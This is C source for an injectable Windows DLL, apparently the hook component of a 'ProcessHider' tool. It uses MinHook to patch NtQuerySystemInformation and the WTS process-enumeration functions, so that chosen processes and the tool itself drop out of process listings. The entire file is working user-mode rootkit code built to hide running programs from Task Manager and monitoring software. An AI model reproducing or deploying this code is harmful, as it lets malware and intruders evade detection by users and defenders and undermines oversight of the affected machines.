#include <windows.h>
#include <winternl.h>
#include <wtsapi32.h>
#include <stdio.h>
#include "shared.h"
#include "MinHook.h"

#define SystemProcessInformation 5

typedef NTSTATUS (NTAPI *pfnNtQuerySystemInformation)(
    ULONG SystemInformationClass,
    PVOID SystemInformation,
    ULONG SystemInformationLength,
    PULONG ReturnLength
);

typedef BOOL (WINAPI *pfnWTSEnumerateProcessesW)(
    HANDLE hServer,
    DWORD Reserved,
    DWORD Version,
    PWTS_PROCESS_INFOW *ppProcessInfo,
    DWORD *pCount
);

typedef struct _WTS_PROCESS_INFO_EXW {
    DWORD         SessionId;
    DWORD         ProcessId;
    LPWSTR        pProcessName;
    PSID          pUserSid;
    DWORD         NumberOfThreads;
    DWORD         HandleCount;
    DWORD         PagefileUsage;
    DWORD         PeakPagefileUsage;
    DWORD         WorkingSetSize;
    DWORD         PeakWorkingSetSize;
    LARGE_INTEGER UserTime;
    LARGE_INTEGER KernelTime;
} WTS_PROCESS_INFO_EXW, *PWTS_PROCESS_INFO_EXW;

typedef BOOL (WINAPI *pfnWTSEnumerateProcessesExW)(
    HANDLE hServer,
    DWORD *pLevel,
    DWORD SessionId,
    LPWSTR *ppBuffer,
    DWORD *pCount
);

static pfnNtQuerySystemInformation pOriginalNtQuerySystemInformation = NULL;
static pfnWTSEnumerateProcessesW pOriginalWTSEnumerateProcessesW = NULL;
static pfnWTSEnumerateProcessesExW pOriginalWTSEnumerateProcessesExW = NULL;

static HIDER_SHARED_CONFIG *g_pSharedConfig = NULL;
static HANDLE g_hSharedMemory = NULL;

typedef struct _MY_SYSTEM_PROCESS_INFORMATION {
    ULONG NextEntryOffset;
    ULONG NumberOfThreads;
    LARGE_INTEGER WorkingSetPrivateSize;
    ULONG HardFaultCount;
    ULONG NumberOfThreadsHighWatermark;
    ULONGLONG CycleTime;
    LARGE_INTEGER CreateTime;
    LARGE_INTEGER UserTime;
    LARGE_INTEGER KernelTime;
    UNICODE_STRING ImageName;
    LONG BasePriority;
    HANDLE UniqueProcessId;
    HANDLE InheritedFromUniqueProcessId;
    ULONG HandleCount;
    ULONG SessionId;
    ULONG_PTR UniqueProcessKey;
    SIZE_T PeakVirtualSize;
    SIZE_T VirtualSize;
    ULONG PageFaultCount;
    SIZE_T PeakWorkingSetSize;
    SIZE_T WorkingSetSize;
    SIZE_T QuotaPeakPagedPoolUsage;
    SIZE_T QuotaPagedPoolUsage;
    SIZE_T QuotaPeakNonPagedPoolUsage;
    SIZE_T QuotaNonPagedPoolUsage;
    SIZE_T PagefileUsage;
    SIZE_T PeakPagefileUsage;
    SIZE_T PrivatePageCount;
    LARGE_INTEGER ReadOperationCount;
    LARGE_INTEGER WriteOperationCount;
    LARGE_INTEGER OtherOperationCount;
    LARGE_INTEGER ReadTransferCount;
    LARGE_INTEGER WriteTransferCount;
    LARGE_INTEGER OtherTransferCount;
} MY_SYSTEM_PROCESS_INFORMATION, *PMY_SYSTEM_PROCESS_INFORMATION;

static BOOL InitSharedMemory(VOID) {
    if (g_pSharedConfig != NULL) return TRUE;

    g_hSharedMemory = OpenFileMappingW(FILE_MAP_ALL_ACCESS, FALSE, SHARED_MEM_NAME);
    if (g_hSharedMemory == NULL) {
        g_hSharedMemory = CreateFileMappingW(
            INVALID_HANDLE_VALUE, NULL, PAGE_READWRITE, 0, sizeof(HIDER_SHARED_CONFIG), SHARED_MEM_NAME
        );
    }

    if (g_hSharedMemory != NULL) {
        g_pSharedConfig = (HIDER_SHARED_CONFIG*)MapViewOfFile(
            g_hSharedMemory, FILE_MAP_ALL_ACCESS, 0, 0, sizeof(HIDER_SHARED_CONFIG)
        );
    }

    return (g_pSharedConfig != NULL);
}

static BOOL StrContainsIC(PCWSTR haystack, PCWSTR needle) {
    if (!haystack || !needle) return FALSE;
    if (needle[0] == L'\0') return TRUE;

    WCHAR hLower[256], nLower[256];
    wcscpy_s(hLower, 256, haystack);
    wcscpy_s(nLower, 256, needle);
    _wcslwr_s(hLower, 256);
    _wcslwr_s(nLower, 256);

    return (wcsstr(hLower, nLower) != NULL);
}

static BOOL ShouldHideProcess(DWORD pid, PCWSTR imageBuffer) {
    if (!g_pSharedConfig || !g_pSharedConfig->isEnabled) {
        return FALSE;
    }

    // Always hide ProcessHiderGUI.exe itself
    if (imageBuffer != NULL && StrContainsIC(imageBuffer, L"ProcessHiderGUI")) {
        return TRUE;
    }
    
    // Check PID matching
    if (g_pSharedConfig->hideByPid && g_pSharedConfig->targetPid != 0) {
        if (pid == g_pSharedConfig->targetPid) {
            return TRUE;
        }
    }

    // Check Name matching
    if (g_pSharedConfig->hideByName && imageBuffer != NULL && g_pSharedConfig->targetName[0] != L'\0') {
        if (StrContainsIC(imageBuffer, g_pSharedConfig->targetName)) {
            return TRUE;
        }

        // Strip .exe suffix and check substring
        WCHAR cleanTarget[MAX_TARGET_NAME];
        wcscpy_s(cleanTarget, MAX_TARGET_NAME, g_pSharedConfig->targetName);
        WCHAR *dot = wcsrchr(cleanTarget, L'.');
        if (dot && _wcsicmp(dot, L".exe") == 0) {
            *dot = L'\0';
        }
        if (cleanTarget[0] != L'\0' && StrContainsIC(imageBuffer, cleanTarget)) {
            return TRUE;
        }
    }

    return FALSE;
}

static NTSTATUS NTAPI HookedNtQuerySystemInformation(
    ULONG SystemInformationClass,
    PVOID SystemInformation,
    ULONG SystemInformationLength,
    PULONG ReturnLength
) {
    NTSTATUS status = pOriginalNtQuerySystemInformation(
        SystemInformationClass,
        SystemInformation,
        SystemInformationLength,
        ReturnLength
    );

    if (SystemInformationClass == SystemProcessInformation && status == 0 && SystemInformation != NULL) {
        InitSharedMemory();

        if (g_pSharedConfig != NULL && g_pSharedConfig->isEnabled) {
            PMY_SYSTEM_PROCESS_INFORMATION pCurr = (PMY_SYSTEM_PROCESS_INFORMATION)SystemInformation;
            PMY_SYSTEM_PROCESS_INFORMATION pPrev = NULL;

            while (pCurr != NULL) {
                DWORD pid = (DWORD)(ULONG_PTR)pCurr->UniqueProcessId;
                PCWSTR pName = (pCurr->ImageName.Buffer != NULL) ? pCurr->ImageName.Buffer : L"";

                if (ShouldHideProcess(pid, pName)) {
                    g_pSharedConfig->hiddenCountTotal++;

                    if (pPrev != NULL) {
                        if (pCurr->NextEntryOffset != 0) {
                            pPrev->NextEntryOffset += pCurr->NextEntryOffset;
                        } else {
                            pPrev->NextEntryOffset = 0;
                        }
                        
                        ULONG curOffset = pCurr->NextEntryOffset;
                        if (curOffset == 0) {
                            break;
                        }
                        pCurr = (PMY_SYSTEM_PROCESS_INFORMATION)((PBYTE)pCurr + curOffset);
                        continue;
                    } else {
                        if (pCurr->NextEntryOffset != 0) {
                            PMY_SYSTEM_PROCESS_INFORMATION pEnd = pCurr;
                            while (pEnd->NextEntryOffset != 0) {
                                pEnd = (PMY_SYSTEM_PROCESS_INFORMATION)((PBYTE)pEnd + pEnd->NextEntryOffset);
                            }
                            SIZE_T restBytes = ((PBYTE)pEnd - (PBYTE)pCurr) + sizeof(MY_SYSTEM_PROCESS_INFORMATION) + 0x200;
                            memmove(pCurr, (PBYTE)pCurr + pCurr->NextEntryOffset, restBytes);
                            continue;
                        } else {
                            break;
                        }
                    }
                }

                pPrev = pCurr;
                if (pCurr->NextEntryOffset == 0) {
                    break;
                }
                pCurr = (PMY_SYSTEM_PROCESS_INFORMATION)((PBYTE)pCurr + pCurr->NextEntryOffset);
            }
        }
    }

    return status;
}

static BOOL WINAPI HookedWTSEnumerateProcessesW(
    HANDLE hServer,
    DWORD Reserved,
    DWORD Version,
    PWTS_PROCESS_INFOW *ppProcessInfo,
    DWORD *pCount
) {
    BOOL result = pOriginalWTSEnumerateProcessesW(hServer, Reserved, Version, ppProcessInfo, pCount);

    if (result && ppProcessInfo && *ppProcessInfo && pCount && *pCount > 0) {
        InitSharedMemory();
        if (g_pSharedConfig != NULL && g_pSharedConfig->isEnabled) {
            PWTS_PROCESS_INFOW pList = *ppProcessInfo;
            DWORD count = *pCount;
            DWORD writeIdx = 0;

            for (DWORD readIdx = 0; readIdx < count; readIdx++) {
                DWORD pid = pList[readIdx].ProcessId;
                PCWSTR pName = pList[readIdx].pProcessName;

                if (ShouldHideProcess(pid, pName)) {
                    g_pSharedConfig->hiddenCountTotal++;
                    continue;
                }

                if (writeIdx != readIdx) {
                    pList[writeIdx] = pList[readIdx];
                }
                writeIdx++;
            }

            *pCount = writeIdx;
        }
    }

    return result;
}

static BOOL WINAPI HookedWTSEnumerateProcessesExW(
    HANDLE hServer,
    DWORD *pLevel,
    DWORD SessionId,
    LPWSTR *ppBuffer,
    DWORD *pCount
) {
    BOOL result = pOriginalWTSEnumerateProcessesExW(hServer, pLevel, SessionId, ppBuffer, pCount);

    if (result && ppBuffer && *ppBuffer && pCount && *pCount > 0 && pLevel && *pLevel == 1) {
        InitSharedMemory();
        if (g_pSharedConfig != NULL && g_pSharedConfig->isEnabled) {
            PWTS_PROCESS_INFO_EXW pList = (PWTS_PROCESS_INFO_EXW)*ppBuffer;
            DWORD count = *pCount;
            DWORD writeIdx = 0;

            for (DWORD readIdx = 0; readIdx < count; readIdx++) {
                DWORD pid = pList[readIdx].ProcessId;
                PCWSTR pName = pList[readIdx].pProcessName;

                if (ShouldHideProcess(pid, pName)) {
                    g_pSharedConfig->hiddenCountTotal++;
                    continue;
                }

                if (writeIdx != readIdx) {
                    pList[writeIdx] = pList[readIdx];
                }
                writeIdx++;
            }

            *pCount = writeIdx;
        }
    }

    return result;
}

static BOOL InstallHook(VOID) {
    if (MH_Initialize() != MH_OK) {
        return FALSE;
    }

    // 1. Hook NtQuerySystemInformation in ntdll.dll
    HMODULE hNtdll = GetModuleHandleW(L"ntdll.dll");
    if (hNtdll) {
        pfnNtQuerySystemInformation pNtQuery = (pfnNtQuerySystemInformation)GetProcAddress(hNtdll, "NtQuerySystemInformation");
        if (pNtQuery) {
            MH_CreateHook(pNtQuery, (LPVOID)&HookedNtQuerySystemInformation, (LPVOID*)&pOriginalNtQuerySystemInformation);
        }
    }

    // 2. Hook WTSEnumerateProcessesW in wtsapi32.dll
    HMODULE hWts = GetModuleHandleW(L"wtsapi32.dll");
    if (!hWts) {
        hWts = LoadLibraryW(L"wtsapi32.dll");
    }
    if (hWts) {
        pfnWTSEnumerateProcessesW pWtsEnum = (pfnWTSEnumerateProcessesW)GetProcAddress(hWts, "WTSEnumerateProcessesW");
        if (pWtsEnum) {
            MH_CreateHook(pWtsEnum, (LPVOID)&HookedWTSEnumerateProcessesW, (LPVOID*)&pOriginalWTSEnumerateProcessesW);
        }

        pfnWTSEnumerateProcessesExW pWtsEnumEx = (pfnWTSEnumerateProcessesExW)GetProcAddress(hWts, "WTSEnumerateProcessesExW");
        if (pWtsEnumEx) {
            MH_CreateHook(pWtsEnumEx, (LPVOID)&HookedWTSEnumerateProcessesExW, (LPVOID*)&pOriginalWTSEnumerateProcessesExW);
        }
    }

    if (MH_EnableHook(MH_ALL_HOOKS) != MH_OK) {
        return FALSE;
    }

    return TRUE;
}

static VOID RemoveHook(VOID) {
    MH_DisableHook(MH_ALL_HOOKS);
    MH_Uninitialize();

    if (g_pSharedConfig != NULL) {
        UnmapViewOfFile(g_pSharedConfig);
        g_pSharedConfig = NULL;
    }
    if (g_hSharedMemory != NULL) {
        CloseHandle(g_hSharedMemory);
        g_hSharedMemory = NULL;
    }
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    switch (fdwReason) {
        case DLL_PROCESS_ATTACH:
            DisableThreadLibraryCalls(hinstDLL);
            InitSharedMemory();
            if (g_pSharedConfig != NULL) {
                g_pSharedConfig->isDllInjected = TRUE;
            }
            InstallHook();
            break;
        case DLL_PROCESS_DETACH:
            if (g_pSharedConfig != NULL) {
                g_pSharedConfig->isDllInjected = FALSE;
            }
            RemoveHook();
            break;
    }
    return TRUE;
}
